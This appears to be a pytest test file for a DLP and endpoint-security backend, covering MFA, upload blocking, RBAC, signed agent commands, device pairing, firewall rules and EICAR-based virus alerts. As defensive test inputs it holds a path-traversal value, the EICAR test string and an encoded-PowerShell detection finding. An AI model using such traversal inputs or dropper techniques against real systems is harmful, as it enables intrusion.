"""Tests for TOTP MFA, Offline Agent Queue, Agent Health, False-Positive Suppression, Exposure & Browser Upload DLP."""

from datetime import datetime, timezone
from pathlib import Path
import httpx
from fastapi.testclient import TestClient

from app.config import get_settings
from app.main import create_app
from app.mfa import compute_totp
from dlp_agent.client import BackendClient


def _setup_env(tmp_path: Path, monkeypatch) -> None:
    monkeypatch.setenv("DLP_DATABASE_PATH", str(tmp_path / "dlp_gaps.db"))
    monkeypatch.setenv("DLP_PROTECTED_VAULT_DIR", str(tmp_path / "protected_vault"))
    monkeypatch.setenv("DLP_PROTECTED_DIRS", str(tmp_path / "protected_files"))
    monkeypatch.setenv("DLP_QUARANTINE_DIR", str(tmp_path / "quarantine_demo"))
    monkeypatch.setenv("DLP_AGENT_API_KEY", "test-agent-key-123456")
    monkeypatch.setenv("DLP_JWT_SECRET", "super-strong-jwt-secret-key-at-least-32-chars")
    monkeypatch.setenv("DLP_BOOTSTRAP_FIRST_USER_ADMIN", "true")
    (tmp_path / "protected_files").mkdir(parents=True, exist_ok=True)
    get_settings.cache_clear()


def test_totp_mfa_suppression_exposure_shadow_health_and_browser_dlp(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    agent_hdr = {"X-API-Key": "test-agent-key-123456"}

    # Place unencrypted confidential file inside protected_files for Exposure Audit
    (tmp_path / "protected_files" / "exposed_kyc.txt").write_text(
        "CONFIDENTIAL\nCustomer Aadhaar: 799273987131\nPAN: ABCDE1234F\n",
        encoding="utf-8",
    )

    with TestClient(app) as client:
        reg = client.post("/api/v1/auth/register", json={"username": "admin_mfa", "password": "Password1!"})
        assert reg.status_code == 201
        tok0 = client.post("/api/v1/auth/login", json={"username": "admin_mfa", "password": "Password1!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok0}"}

        # 1. TOTP MFA Setup, Enable, Required Login Check, Disable
        setup = client.post("/api/v1/auth/mfa/setup", headers=hdr)
        assert setup.status_code == 200
        secret = setup.json()["secret"]
        assert "<svg" in setup.json()["qr_svg"]

        otp = compute_totp(secret)
        en = client.post("/api/v1/auth/mfa/enable", headers=hdr, json={"code": otp})
        assert en.status_code == 200

        no_otp = client.post("/api/v1/auth/login", json={"username": "admin_mfa", "password": "Password1!"})
        assert no_otp.status_code == 401
        assert "MFA_REQUIRED" in no_otp.json()["detail"]

        ok_mfa = client.post(
            "/api/v1/auth/login",
            json={"username": "admin_mfa", "password": "Password1!", "totp_code": compute_totp(secret)},
        )
        assert ok_mfa.status_code == 200
        assert ok_mfa.json()["user"]["mfa_enabled"] is True

        dis = client.post("/api/v1/auth/mfa/disable", headers=hdr, json={"code": compute_totp(secret)})
        assert dis.status_code == 200

        # 2. Browser Upload Guard Blocks Shadow Cloud / Sensitive PII Upload
        brw = client.post(
            "/api/v1/browser/upload-check",
            headers=hdr,
            json={
                "destination_url": "https://mega.nz/upload",
                "file_name": "Customer_Aadhaar_List.txt",
                "content_text": "Customer Aadhaar 799273987131 PAN ABCDE1234F",
            },
        )
        assert brw.status_code == 200
        assert brw.json()["allowed"] is False
        assert brw.json()["action"] == "BLOCK"
        assert brw.json()["shadow_cloud_detected"] is True
        alert_id = brw.json()["alert_id"]
        assert alert_id is not None

        # 3. False-Positive Marking & Suppression Rules
        fp = client.post(
            f"/api/v1/alerts/{alert_id}/action",
            headers=hdr,
            json={"action": "mark_false_positive", "note": "Approved test upload"},
        )
        assert fp.status_code == 200
        assert fp.json()["alert"]["status"] == "false_positive"

        supp = client.post(
            "/api/v1/suppressions",
            headers=hdr,
            json={"rule_type": "file_name", "match_value": "safe_fixture.csv", "reason": "Synthetic test data"},
        )
        assert supp.status_code == 201
        suppressed_ev = client.post(
            "/api/v1/events",
            headers=agent_hdr,
            json={
                "event_uuid": "evt-suppressed-1",
                "device_id": "WIN-TEST-HEALTH",
                "username": "admin_mfa",
                "event_type": "usb_file_created",
                "source_channel": "usb_drive",
                "file_name": "safe_fixture.csv",
                "file_ext": ".csv",
                "file_size_bytes": 5000,
                "extraction_status": "extracted",
                "char_count": 100,
                "word_count": 20,
                "drive_letter": "E:",
                "redacted_excerpt": "Aadhaar ****1234",
                "occurred_at": datetime.now(timezone.utc).isoformat(),
                "ml_findings": {"pii_score": 95.0, "pii_entity_counts": {"IN_AADHAAR": 1}},
            },
        )
        assert suppressed_ev.status_code == 201
        assert suppressed_ev.json()["alert"] is None

        # 4. Data Exposure Scan, Shadow IT Inventory & Agent Health
        exp = client.get("/api/v1/exposure/scan", headers=hdr).json()
        assert exp["total_exposed"] >= 1
        assert any(i["file_name"] == "exposed_kyc.txt" and not i["vault_protected"] for i in exp["exposed_files"])

        sh = client.get("/api/v1/shadow-it/inventory", headers=hdr).json()
        assert "mega.nz" in sh["monitored_cloud_domains"]

        ah = client.get("/api/v1/agents/health", headers=hdr).json()
        assert any(a["device_id"] == "WIN-TEST-HEALTH" and a["agent_health"] == "online" for a in ah)

        # 5. Three-tier RBAC ('user' vs 'analyst' vs 'admin') + Retention Purge
        u_reg = client.post(
            "/api/v1/auth/users",
            headers=hdr,
            json={"username": "basic_user1", "password": "Password1!", "role": "user"},
        )
        assert u_reg.status_code == 201
        u_tok = client.post("/api/v1/auth/login", json={"username": "basic_user1", "password": "Password1!"}).json()["access_token"]
        u_hdr = {"Authorization": f"Bearer {u_tok}"}

        # Basic user can protect own file in vault, but CANNOT run analyst/admin SOC operations
        assert client.post(f"/api/v1/alerts/{alert_id}/action", headers=u_hdr, json={"action": "acknowledge"}).status_code == 403
        assert client.get("/api/v1/exposure/scan", headers=u_hdr).status_code == 403
        assert client.post("/api/v1/system/retention-purge", headers=u_hdr, json={"retention_days": 30}).status_code == 403

        purge = client.post("/api/v1/system/retention-purge", headers=hdr, json={"retention_days": 30})
        assert purge.status_code == 200
        assert "Retention policy (30d)" in purge.json()["message"]

        # 6. Signed expiring remote commands + Agent HMAC & Replay verification + WebSocket telemetry
        from dlp_agent.config import AgentSettings
        from dlp_agent.main import EndpointAgent

        client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "WIN-SIGNED-01", "device_name": "Signed Agent", "owner_username": "admin_mfa", "os_platform": "Windows 11"},
        )
        queued = client.post("/api/v1/scanner/system-scan", headers=hdr, json={"device_id": "WIN-SIGNED-01"})
        assert queued.status_code == 201
        cmd_id = queued.json()["pending_command_id"]
        cmds = client.get("/api/v1/agent/commands/WIN-SIGNED-01", headers=agent_hdr).json()
        target_cmd = next(c for c in cmds if c["command_id"] == cmd_id)
        assert target_cmd["signature"] and target_cmd["nonce"] and target_cmd["expires_at"]

        agent_cfg = AgentSettings(
            backend_url="http://127.0.0.1:8000",
            agent_api_key="test-agent-key-123456",
            device_id="WIN-SIGNED-01",
            monitored_dir=str(tmp_path / "protected_files"),
        )
        agent_inst = EndpointAgent(agent_cfg)
        try:
            ok_sig, reason_ok = agent_inst.verify_remote_command(target_cmd)
            assert ok_sig is True and reason_ok == "ok"
            # Replay same command nonce -> rejected
            ok_rep, reason_rep = agent_inst.verify_remote_command(target_cmd)
            assert ok_rep is False and "Replay" in reason_rep
            # Tampered signature -> rejected
            bad_cmd = dict(target_cmd, nonce="freshnonce123", signature="0" * 64)
            ok_tamper, _ = agent_inst.verify_remote_command(bad_cmd)
            assert ok_tamper is False
        finally:
            agent_inst.client.close()

        # Duplicate backend command completion replay rejected (409 Conflict)
        done1 = client.post(
            f"/api/v1/agent/commands/{cmd_id}/complete",
            headers=agent_hdr,
            json={"device_id": "WIN-SIGNED-01", "status": "completed", "result": {"ok": True}},
        )
        assert done1.status_code == 200
        done2 = client.post(
            f"/api/v1/agent/commands/{cmd_id}/complete",
            headers=agent_hdr,
            json={"device_id": "WIN-SIGNED-01", "status": "completed", "result": {"ok": True}},
        )
        assert done2.status_code == 409

        # Authenticated WebSocket telemetry check
        with client.websocket_connect(f"/ws/telemetry?token={tok0}") as ws:
            hello = ws.receive_json()
            assert hello["type"] == "connected"
            ws.send_text("ping")
            pulse = ws.receive_json()
            assert pulse["type"] == "pulse"


def test_offline_agent_event_queue_and_flush(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    queue_file = tmp_path / "offline_queue.jsonl"

    def _failing_handler(request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("Backend down", request=request)

    offline_client = BackendClient(
        backend_url="http://127.0.0.1:9999",
        api_key="test-agent-key-123456",
        transport=httpx.MockTransport(_failing_handler),
        offline_queue_path=queue_file,
    )
    sample_ev = {
        "event_uuid": "evt-offline-spool-1",
        "device_id": "WIN-OFFLINE-01",
        "username": "offline_user",
        "event_type": "file_created",
        "source_channel": "protected_folder",
        "file_name": "offline_secret.txt",
        "file_ext": ".txt",
        "file_size_bytes": 120,
        "extraction_status": "extracted",
        "char_count": 30,
        "word_count": 5,
        "redacted_excerpt": "Offline draft",
        "occurred_at": datetime.now(timezone.utc).isoformat(),
    }
    res = offline_client.send_event(sample_ev)
    assert res["queued_offline"] is True
    assert offline_client.pending_offline_count() == 1
    offline_client.close()

    # Now replay queued event against real live FastAPI TestClient transport
    app = create_app()
    with TestClient(app) as tc:
        delivered = []

        def _ok_handler(request: httpx.Request) -> httpx.Response:
            r = tc.post("/api/v1/events", json=sample_ev, headers={"X-API-Key": "test-agent-key-123456"})
            delivered.append(r.status_code)
            return httpx.Response(r.status_code, json=r.json())

        online_client = BackendClient(
            backend_url="http://testserver",
            api_key="test-agent-key-123456",
            transport=httpx.MockTransport(_ok_handler),
            offline_queue_path=queue_file,
        )
        flushed = online_client.flush_offline_queue()
        assert flushed == 1
        assert delivered == [201]
        assert online_client.pending_offline_count() == 0
        online_client.close()


def test_mobile_pairing_ports_ipv6_and_lan_cors(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        reg = client.post(
            "/api/v1/auth/register",
            json={"username": "portcheck", "password": "Password1!"},
        )
        assert reg.status_code == 201
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "portcheck", "password": "Password1!"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # Policy exposes live backend port & LAN IP for Inventory UI
        pol = client.get("/api/v1/settings/policy", headers=hdr)
        assert pol.status_code == 200
        assert pol.json()["api_port"] == 8000

        # Localhost & IPv6 loopback pairing links resolve port cleanly (never blank/broken)
        for host_val in ("localhost:8000", "[::1]:8000", "127.0.0.1:8000"):
            resp = client.post(
                "/api/v1/devices/pair-link",
                headers={**hdr, "Host": host_val},
                json={
                    "device_type": "Phone",
                    "device_name": "Galaxy LAN",
                    "owner_username": "portcheck",
                    "os_platform": "Android",
                },
            )
            assert resp.status_code == 200
            data = resp.json()
            assert data["server_port"] == 8000
            assert ":8000/pair/" in data["pair_url"]
            assert data["mobile_app_url"].endswith(":8080")

        # CORS preflight from phone accessing Flutter Web (:8080) over Wi-Fi LAN IP must succeed
        cors_resp = client.options(
            "/api/v1/auth/login",
            headers={
                "Origin": "http://192.168.0.119:8080",
                "Access-Control-Request-Method": "POST",
            },
        )
        assert cors_resp.status_code == 200
        assert cors_resp.headers.get("access-control-allow-origin") == "http://192.168.0.119:8080"

        # Responsive mobile navigation & pairing dual-launch links present
        dash_html = client.get("/dashboard").text
        assert "mobileBottomNav" in dash_html
        assert "toggleMobileMenu" in dash_html
        assert "mob-drawer-backdrop" in dash_html

        pair_landing = client.get(f"/pair/{data['token']}", headers={"Host": "192.168.0.119:8000"})
        assert pair_landing.status_code == 200
        assert "Open Flutter Mobile App UI (Port 8080)" in pair_landing.text
        assert "@media (max-width: 1080px)" in dash_html
        assert "@media (max-width: 390px)" in dash_html
        assert "ioc-form-grid" in dash_html
        assert "Connected Mobiles &amp; Tablets Summary" in dash_html


def test_device_model_parsing_and_pair_telemetry(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "devinspect", "password": "Password1!"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "devinspect", "password": "Password1!"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # 1. Android Chrome device UA with hardware model code SM-S918B -> Samsung Galaxy (SM-S918B)
        p_phone = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "Work Phone", "owner_username": "devinspect", "os_platform": "Android"},
        ).json()
        r_phone = client.get(
            f"/pair/{p_phone['token']}",
            headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36"},
        )
        assert r_phone.status_code == 200
        assert "Samsung Galaxy (SM-S918B)" in r_phone.text

        # Enrich via pair-telemetry endpoint (high-entropy screen size)
        tel = client.post(
            "/api/v1/devices/pair-telemetry",
            json={"token": p_phone["token"], "device_model": "SM-S918B", "device_category": "Phone", "screen_info": "412x915"},
        )
        assert tel.status_code == 200
        assert tel.json()["screen_info"] == "412x915"
        assert tel.json()["device_category"] == "Phone"

        # 2. Firefox Android 12 mobile UA (no model token) -> Android 12 Smartphone + Firefox 162
        p_ff = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "Firefox Phone", "owner_username": "devinspect", "os_platform": "Android"},
        ).json()
        client.get(
            f"/pair/{p_ff['token']}",
            headers={"User-Agent": "Mozilla/5.0 (Android 12; Mobile; rv:162.0) Gecko/162.0 Firefox/162.0"},
        )

        # 3. iPad Tablet UA -> Apple iPad + Tablet category
        p_tab = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Tablet", "device_name": "Executive iPad", "owner_username": "devinspect", "os_platform": "iPadOS"},
        ).json()
        client.get(
            f"/pair/{p_tab['token']}",
            headers={"User-Agent": "Mozilla/5.0 (iPad; CPU OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Version/17.0 Mobile/15E148 Safari/604.1"},
        )

        devs = {d["device_id"]: d for d in client.get("/api/v1/devices", headers=hdr).json()}
        assert devs[p_phone["device_id"]]["device_model"] == "Samsung Galaxy (SM-S918B)"
        assert devs[p_phone["device_id"]]["browser_agent"] == "Chrome 131"
        assert devs[p_ff["device_id"]]["device_model"] == "Android 12 Smartphone"
        assert devs[p_ff["device_id"]]["browser_agent"] == "Firefox 162"
        assert devs[p_tab["device_id"]]["device_model"] == "Apple iPad"
        assert devs[p_tab["device_id"]]["device_category"] == "Tablet"


def test_one_time_pairing_and_automatic_removal_cleanup(tmp_path: Path, monkeypatch) -> None:
    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        client.post(
            "/api/v1/auth/register",
            json={"username": "admin_once", "password": "Password1!"},
        )
        tok = client.post(
            "/api/v1/auth/login",
            json={"username": "admin_once", "password": "Password1!"},
        ).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        pair = client.post(
            "/api/v1/devices/pair-link",
            headers=hdr,
            json={"device_type": "Phone", "device_name": "OneTime Phone", "owner_username": "admin_once", "os_platform": "Android"},
        ).json()

        # First pairing open succeeds cleanly
        first = client.get(
            f"/pair/{pair['token']}",
            headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13; Pixel 8) AppleWebKit/537.36 Chrome/131.0.0.0 Mobile Safari/537.36"},
        )
        assert first.status_code == 200 and "Device Connected to AstraSentinex" in first.text

        # Second pairing open with same QR/link MUST fail with 410 Gone (strictly one-time)
        second = client.get(
            f"/pair/{pair['token']}",
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"},
        )
        assert second.status_code == 410 and "Already Used" in second.text

        # Original paired phone model stays intact (not overwritten by second device)
        devs = client.get("/api/v1/devices", headers=hdr).json()
        assert len(devs) == 1
        assert devs[0]["device_model"] == "Google Pixel 8"
        assert len([n for n in client.get("/api/v1/notifications", headers=hdr).json() if n["device_id"] == pair["device_id"]]) == 1

        # Removing the device clears authorized_devices, pairing_tokens, and stale connection notifications automatically
        rem = client.delete(f"/api/v1/devices/{pair['device_id']}", headers={"X-API-Key": "test-agent-key-123456"})
        assert rem.status_code == 200
        assert client.get("/api/v1/devices", headers=hdr).json() == []
        assert [n for n in client.get("/api/v1/notifications", headers=hdr).json() if n["device_id"] == pair["device_id"]] == []

        # Telemetry update or re-open on removed device cannot resurrect it
        assert client.post("/api/v1/devices/pair-telemetry", json={"token": pair["token"], "device_model": "Pixel 8"}).status_code == 404
        assert client.get(f"/pair/{pair['token']}").status_code == 404


def test_dashboard_html_has_balanced_try_catch_and_renders_login(tmp_path: Path, monkeypatch) -> None:
    import re

    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    with TestClient(app) as client:
        resp = client.get("/dashboard")
        assert resp.status_code == 200
        html_text = resp.text
        m = re.search(r"<script>([\s\S]*)</script>", html_text)
        assert m is not None
        js = m.group(1)
        try_count = len(re.findall(r"\btry\s*\{", js))
        catch_count = len(re.findall(r"\}\s*catch\b", js))
        assert try_count == catch_count and try_count > 10


def test_windows_amsi_and_kernel_os_endpoints(tmp_path: Path, monkeypatch) -> None:
    import platform
    from dlp_ml.malware_rules import scan_windows_amsi_buffer

    # 1. Direct Windows Kernel AMSI scan check (forced in test on Windows host)
    amsi_res = scan_windows_amsi_buffer(
        "Write-Host 'SentinelDLP benign PowerShell probe'",
        "safe_probe.ps1",
        force_in_test=True,
    )
    if platform.system().lower() == "windows":
        assert amsi_res["checked"] is True
        assert amsi_res["verdict"] in ("clean", "not_detected")
    else:
        assert amsi_res["verdict"] == "unavailable"

    _setup_env(tmp_path, monkeypatch)
    safe_file = tmp_path / "protected_files" / "note.txt"
    safe_file.write_text("Quarterly budget notes without malware.\n", encoding="utf-8")
    outside_file = tmp_path / "outside.txt"
    outside_file.write_text("Outside folder file", encoding="utf-8")

    app = create_app()
    with TestClient(app) as client:
        # First user becomes admin (DLP_BOOTSTRAP_FIRST_USER_ADMIN=true)
        assert client.post("/api/v1/auth/register", json={"username": "kern_admin", "password": "Password1!"}).status_code == 201
        admin_tok = client.post("/api/v1/auth/login", json={"username": "kern_admin", "password": "Password1!"}).json()["access_token"]
        admin_hdr = {"Authorization": f"Bearer {admin_tok}"}

        # Second user is analyst (non-admin)
        assert client.post("/api/v1/auth/register", json={"username": "kern_analyst", "password": "Password1!"}).status_code == 201
        analyst_tok = client.post("/api/v1/auth/login", json={"username": "kern_analyst", "password": "Password1!"}).json()["access_token"]
        analyst_hdr = {"Authorization": f"Bearer {analyst_tok}"}

        # 2. Kernel OS posture
        posture = client.get("/api/v1/kernel-os/posture", headers=analyst_hdr)
        assert posture.status_code == 200
        pdata = posture.json()
        svc_names = {s["name"] for s in pdata["kernel_services"]}
        assert {"WdFilter", "WinDefend", "BFE", "mpssvc"}.issubset(svc_names)
        assert "usb_mode" in pdata

        assert "security_score" in pdata and "posture_grade" in pdata
        assert "defender_engine" in pdata and "driver_summary" in pdata

        # 2b. Live kernel network socket telemetry
        live_tel = client.get("/api/v1/kernel-os/live-telemetry", headers=analyst_hdr)
        assert live_tel.status_code == 200
        assert "connections" in live_tel.json()

        # 3. Defender + AMSI hybrid file scan inside protected_dirs
        scan_ok = client.post(
            "/api/v1/kernel-os/defender-scan",
            headers=analyst_hdr,
            json={"file_path": "note.txt"},
        )
        assert scan_ok.status_code == 200
        sdata = scan_ok.json()
        assert sdata["file_name"] == "note.txt"
        assert sdata["overall_verdict"] in ("clean", "checked_static_only", "malicious")

        # Path traversal outside protected_dirs -> 400
        scan_trav = client.post(
            "/api/v1/kernel-os/defender-scan",
            headers=analyst_hdr,
            json={"file_path": "../outside.txt"},
        )
        assert scan_trav.status_code == 400

        # Nonexistent file inside protected_dirs -> 404
        scan_missing = client.post(
            "/api/v1/kernel-os/defender-scan",
            headers=analyst_hdr,
            json={"file_path": "missing_file.txt"},
        )
        assert scan_missing.status_code == 404

        # 4. WFP Firewall controls enforce Admin RBAC & strict input validation
        fw_non_admin = client.post(
            "/api/v1/kernel-os/firewall/block",
            headers=analyst_hdr,
            json={"target_type": "ip", "target_value": "198.51.100.77"},
        )
        assert fw_non_admin.status_code == 403

        fw_bad_ip = client.post(
            "/api/v1/kernel-os/firewall/block",
            headers=admin_hdr,
            json={"target_type": "ip", "target_value": "not_an_ip"},
        )
        assert fw_bad_ip.status_code == 400

        fw_ok = client.post(
            "/api/v1/kernel-os/firewall/block",
            headers=admin_hdr,
            json={"target_type": "ip", "target_value": "198.51.100.77"},
        )
        assert fw_ok.status_code == 200
        fw_body = fw_ok.json()
        assert fw_body["rule_name"] == "SentinelDLP-Block-198_51_100_77"
        assert fw_body["enforced_in_os_kernel"] is False
        assert "netsh advfirewall" in fw_body["command_preview"]

        # Delete requires admin and strict rule_name prefix
        del_non_admin = client.delete(
            f"/api/v1/kernel-os/firewall/{fw_body['rule_name']}",
            headers=analyst_hdr,
        )
        assert del_non_admin.status_code == 403

        del_bad = client.delete(
            "/api/v1/kernel-os/firewall/BadRuleName",
            headers=admin_hdr,
        )
        assert del_bad.status_code == 400

        del_ok = client.delete(
            f"/api/v1/kernel-os/firewall/{fw_body['rule_name']}",
            headers=admin_hdr,
        )
        assert del_ok.status_code == 200
        assert del_ok.json()["removed"] is True

        # 5. SOAR Multi-Layer Containment Playbook (File Quarantine + WFP Block + Alert Update)
        soar_bad = tmp_path / "protected_files" / "soar_bad.txt"
        soar_bad.write_text("Trojan dropper payload placeholder", encoding="utf-8")
        scan_trigger = client.post(
            "/api/v1/scanner/scan-file",
            headers=analyst_hdr,
            json={
                "file_name": "eicar_test_payload.txt",
                "content_base64": "WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=",
                "check_live_intel": False,
            },
        )
        assert scan_trigger.status_code == 201
        trig_alert_id = scan_trigger.json()["alert_id"]
        assert trig_alert_id is not None

        assert client.post("/api/v1/kernel-os/contain-threat", headers=analyst_hdr, json={"remote_ip": "198.51.100.88"}).status_code == 403
        assert client.post("/api/v1/kernel-os/contain-threat", headers=admin_hdr, json={}).status_code == 400

        soar_res = client.post(
            "/api/v1/kernel-os/contain-threat",
            headers=admin_hdr,
            json={"alert_id": trig_alert_id, "file_path": "soar_bad.txt", "remote_ip": "198.51.100.88"},
        )
        assert soar_res.status_code == 200
        sbody = soar_res.json()
        assert len(sbody["actions_executed"]) == 3
        assert not soar_bad.exists()
        assert client.get(f"/api/v1/alerts/{trig_alert_id}", headers=admin_hdr).json()["alert"]["status"] == "simulated_quarantine"

        # 6. Executive Printable HTML Report + WebSocket live push handshake
        html_rep = client.get("/api/v1/reports/export?format=html", headers=analyst_hdr)
        assert html_rep.status_code == 200
        assert "SentinelDLP Executive Security" in html_rep.text
        with client.websocket_connect(f"/ws/telemetry?token={admin_tok}") as ws:
            hello = ws.receive_json()
            assert hello["type"] == "connected"
            ws.send_text("ping")
            pulse = ws.receive_json()
            assert pulse["type"] == "pulse"

        # Verify SOC audit log entries recorded cleanly
        audits = client.get("/api/v1/audit-logs?limit=30", headers=admin_hdr).json()
        actions = {a["action"] for a in audits}
        assert "KERNEL_OS_DEFENDER_AMSI_SCAN" in actions
        assert "KERNEL_OS_WFP_FIREWALL_BLOCK" in actions
        assert "KERNEL_OS_WFP_FIREWALL_UNBLOCK" in actions
        assert "KERNEL_OS_SOAR_CONTAINMENT" in actions


def test_virus_attack_broadcasts_notifications_to_connected_devices(tmp_path: Path, monkeypatch) -> None:
    import base64
    from uuid import uuid4

    _setup_env(tmp_path, monkeypatch)
    app = create_app()
    agent_hdr = {"X-API-Key": "test-agent-key-123456"}

    with TestClient(app) as client:
        assert client.post("/api/v1/auth/register", json={"username": "virus_adm", "password": "Password1!"}).status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "virus_adm", "password": "Password1!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        # Enroll two authorized connected devices (PC + Phone) and one revoked device
        assert client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "WIN11-PC-01", "device_name": "Workstation PC", "owner_username": "virus_adm", "os_platform": "Windows 11"},
        ).status_code == 200
        assert client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "ANDROID-PHONE-01", "device_name": "Pixel Phone", "owner_username": "virus_adm", "os_platform": "Android 14", "device_category": "Phone"},
        ).status_code == 200
        assert client.post(
            "/api/v1/devices/enroll",
            headers=hdr,
            json={"device_id": "REVOKED-OLD-TAB", "device_name": "Revoked Tablet", "owner_username": "virus_adm", "os_platform": "Android", "device_category": "Tablet"},
        ).status_code == 200
        assert client.post("/api/v1/devices/REVOKED-OLD-TAB/status", headers=hdr, json={"status": "revoked"}).status_code == 200

        # Trigger EICAR virus upload scan + WebSocket push listener
        eicar_b64 = base64.b64encode(
            b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        ).decode("ascii")
        with client.websocket_connect(f"/ws/telemetry?token={tok}") as ws:
            assert ws.receive_json()["type"] == "connected"
            res = client.post(
                "/api/v1/scanner/scan-file",
                headers=hdr,
                json={
                    "file_name": "infected_dropper.txt",
                    "content_base64": eicar_b64,
                    "check_live_intel": False,
                    "device_id": "WIN11-PC-01",
                },
            )
            assert res.status_code == 201
            assert res.json()["verdict"] == "malicious"
            ws_push = ws.receive_json()
            assert ws_push["type"] == "telemetry_update"
            assert ws_push["kind"] == "virus_attack"

        # Every connected authorized device receives the virus notification; revoked does NOT
        pc_notifs = client.get("/api/v1/notifications?device_id=WIN11-PC-01", headers=hdr).json()
        phone_notifs = client.get("/api/v1/notifications?device_id=ANDROID-PHONE-01", headers=hdr).json()
        revoked_notifs = client.get("/api/v1/notifications?device_id=REVOKED-OLD-TAB", headers=hdr).json()

        assert any("Virus Attack Detected in File" in n["title"] and n["severity"] == "critical" for n in pc_notifs)
        assert any("Virus Attack Detected in File" in n["title"] and n["severity"] == "critical" for n in phone_notifs)
        assert not any("Virus Attack" in n["title"] for n in revoked_notifs)

        # Real-time endpoint malware event also notifies all connected authorized devices
        ev_res = client.post(
            "/api/v1/events",
            headers=agent_hdr,
            json={
                "event_uuid": str(uuid4()),
                "device_id": "WIN11-PC-01",
                "username": "virus_adm",
                "event_type": "file_created",
                "source_channel": "protected_folder",
                "file_path": str(tmp_path / "protected_files" / "trojan.ps1"),
                "file_name": "trojan.ps1",
                "file_ext": ".ps1",
                "file_size_bytes": 512,
                "ml_findings": {
                    "pii_entity_counts": {},
                    "pii_score": 0.0,
                    "content_confidential_prob": 0.1,
                    "threat_score": 96.0,
                    "malware_detected": True,
                    "threat_category": "PowerShell Trojan Dropper",
                    "threat_findings": [{"rule_id": "ps_encoded_exec", "severity": "critical", "title": "Encoded PowerShell Payload"}],
                },
                "occurred_at": datetime.now(timezone.utc).isoformat(),
            },
        )
        assert ev_res.status_code == 201
        phone_notifs_after = client.get("/api/v1/notifications?device_id=ANDROID-PHONE-01", headers=hdr).json()
        assert any("Virus" in n["title"] and n["severity"] == "critical" for n in phone_notifs_after)


def test_desktop_tray_helpers_and_ico_generation(tmp_path):
    import importlib
    import sys
    from PIL import Image

    root = Path(__file__).resolve().parents[1]
    if str(root) not in sys.path:
        sys.path.insert(0, str(root))

    desktop_tray = importlib.import_module("scripts.desktop_tray")

    env_file = tmp_path / ".env"
    env_file.write_text(
        "# sample comment\nDLP_PORT=8000\nDLP_ENV=\"local-desktop\"\n",
        encoding="utf-8",
    )
    parsed = desktop_tray.load_env_file(env_file)
    assert parsed["DLP_PORT"] == "8000"
    assert parsed["DLP_ENV"] == "local-desktop"

    png_path = tmp_path / "shield.png"
    ico_path = tmp_path / "shield.ico"
    Image.new("RGBA", (128, 128), (16, 185, 129, 255)).save(png_path)

    generated_ico = desktop_tray.ensure_ico_asset(png_path=png_path, ico_path=ico_path)
    assert generated_ico == ico_path
    assert ico_path.exists() and ico_path.stat().st_size > 0

    tray_img = desktop_tray.build_tray_icon_image(png_path=png_path)
    assert tray_img.size[0] == tray_img.size[1] and tray_img.size[0] > 0

    fallback_img = desktop_tray.build_tray_icon_image(png_path=tmp_path / "missing.png")
    assert fallback_img.size[0] == fallback_img.size[1] and fallback_img.size[0] > 0

    browser_path = desktop_tray.find_app_browser()
    assert browser_path is None or (isinstance(browser_path, str) and Path(browser_path).exists())
    assert isinstance(desktop_tray.is_elevated_admin(), bool)


def test_local_tls_cert_generation_and_download_route(tmp_path: Path, monkeypatch) -> None:
    from cryptography import x509

    _setup_env(tmp_path, monkeypatch)
    cert_dir = tmp_path / "certs"
    monkeypatch.setenv("DLP_TLS_CERT_DIR", str(cert_dir))
    get_settings.cache_clear()

    from app.tls_cert import ensure_local_tls_cert

    app = create_app()
    with TestClient(app) as client:
        reg = client.post("/api/v1/auth/register", json={"username": "tlsadmin", "password": "StrongPassword123!"})
        assert reg.status_code == 201
        tok = client.post("/api/v1/auth/login", json={"username": "tlsadmin", "password": "StrongPassword123!"}).json()["access_token"]
        hdr = {"Authorization": f"Bearer {tok}"}

        st0 = client.get("/api/v1/tls/status", headers=hdr)
        assert st0.status_code == 200
        assert st0.json()["cert_ready"] is False

        gen = client.post("/api/v1/tls/generate", headers=hdr)
        assert gen.status_code == 200
        g = gen.json()
        assert g["cert_ready"] is True
        assert "127.0.0.1" in g["san_ips"]
        assert "localhost" in g["san_dns"]
        assert len(g["sha256_fingerprint"]) == 64

        crt = client.get("/download/sentinel-tls.crt")
        assert crt.status_code == 200
        assert "BEGIN CERTIFICATE" in crt.text
